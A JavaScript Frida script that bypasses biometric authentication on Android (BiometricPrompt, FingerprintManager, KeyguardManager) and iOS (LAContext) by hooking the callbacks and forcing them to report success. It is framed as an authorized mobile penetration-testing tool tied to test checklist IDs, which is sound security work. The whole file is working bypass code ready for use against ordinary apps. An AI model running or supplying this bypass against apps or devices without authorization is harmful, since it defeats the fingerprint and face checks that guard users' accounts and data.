// biometric-bypass.js — Bypass biometric (fingerprint/face) local authentication
// Usage: frida -U -f <package> -l biometric-bypass.js
// Tests AND-CL-32/IOS-CL-17/IOS-CL-18: biometric without CryptoObject/keychain binding
// Frida 17 compatible
//
// Codeshare fallback:
//   Android 11+: frida --codeshare krapgras/android-biometric-bypass-update-android-11 -U -f <pkg>

'use strict';

function log(msg) { console.log('[biometric] ' + msg); }

// ---- Android: BiometricPrompt ----
function hookAndroidBiometric() {
  Java.perform(function () {
    // BiometricPrompt.authenticate — force onAuthenticationSucceeded
    try {
      var BP = Java.use('androidx.biometric.BiometricPrompt');
      var AR = Java.use('androidx.biometric.BiometricPrompt$AuthenticationResult');

      BP.authenticate.overload(
        'androidx.biometric.BiometricPrompt$PromptInfo'
      ).implementation = function (info) {
        log('BiometricPrompt.authenticate(PromptInfo) called — no CryptoObject');
        log('forcing onAuthenticationSucceeded');
        var cb = this.mAuthenticationCallback.value;
        var result = AR.$new(null, null);
        cb.onAuthenticationSucceeded.call(cb, result);
      };
      log('BiometricPrompt (no CryptoObject) hooked');
    } catch (e) { log('BiometricPrompt skip: ' + e.message); }

    // With CryptoObject — this one is harder. If CryptoObject is present and bound
    // to AndroidKeyStore, the key operation will fail without a real biometric.
    // Report as "properly implemented" if CryptoObject is non-null.
    try {
      var BP2 = Java.use('androidx.biometric.BiometricPrompt');
      BP2.authenticate.overload(
        'androidx.biometric.BiometricPrompt$PromptInfo',
        'androidx.biometric.BiometricPrompt$CryptoObject'
      ).implementation = function (info, crypto) {
        if (crypto !== null) {
          log('CryptoObject present — biometric is keychain-bound (harder to bypass)');
          log('attempting force-succeed anyway (will fail if key requires user auth)');
        }
        var cb = this.mAuthenticationCallback.value;
        var AR2 = Java.use('androidx.biometric.BiometricPrompt$AuthenticationResult');
        var result = AR2.$new(crypto, null);
        cb.onAuthenticationSucceeded.call(cb, result);
      };
    } catch (e) {}

    // Legacy FingerprintManager (pre-AndroidX)
    try {
      var FM = Java.use('android.hardware.fingerprint.FingerprintManager');
      FM.authenticate.implementation = function (crypto, cancel, flags, cb, handler) {
        log('FingerprintManager.authenticate — forcing success');
        var FR = Java.use('android.hardware.fingerprint.FingerprintManager$AuthenticationResult');
        var result = FR.$new(crypto, null, 0);
        cb.onAuthenticationSucceeded.call(cb, result);
      };
      log('FingerprintManager hooked');
    } catch (e) {}

    // KeyguardManager.isDeviceSecure / isKeyguardSecure
    try {
      var KM = Java.use('android.app.KeyguardManager');
      KM.isDeviceSecure.implementation = function () { return true; };
      KM.isKeyguardSecure.implementation = function () { return true; };
    } catch (e) {}
  });
}

// ---- iOS: LAContext ----
function hookiOSBiometric() {
  if (!ObjC.available) return;

  // LAContext evaluatePolicy:localizedReason:reply:
  try {
    var LACtx = ObjC.classes['LAContext'];
    if (LACtx) {
      Interceptor.attach(LACtx['- evaluatePolicy:localizedReason:reply:'].implementation, {
        onEnter: function (args) {
          var policy = args[2].toInt32();
          var reason = new ObjC.Object(args[3]).toString();
          log('evaluatePolicy:' + policy + ' reason:"' + reason + '"');
          var reply = new ObjC.Block(args[4]);
          var origImpl = reply.implementation;
          reply.implementation = function (success, error) {
            log('forcing reply: success=YES (original was ' + success + ')');
            origImpl(true, null);
          };
        },
        onLeave: function (ret) {}
      });

      // Simpler approach: hook canEvaluatePolicy to return YES
      Interceptor.attach(LACtx['- canEvaluatePolicy:error:'].implementation, {
        onLeave: function (ret) { ret.replace(0x1); }
      });

      // evaluateAccessControl — used with keychain ACL
      try {
        Interceptor.attach(LACtx['- evaluateAccessControl:operation:localizedReason:reply:'].implementation, {
          onEnter: function (args) {
            log('evaluateAccessControl called');
          }
        });
      } catch (_) {}

      log('LAContext hooked — use objection "ios ui biometrics_bypass" for full block replacement');
    }
  } catch (e) { log('LAContext skip: ' + e.message); }
}

// ---- Entry ----
log('Biometric bypass — authorized security testing');
log('Finding criteria: bypass succeeds AND grants access to functionality/data');
log('If CryptoObject/keychain-bound: bypass fails = properly implemented (not a finding)');
if (Java.available) hookAndroidBiometric();
hookiOSBiometric();
log('done');
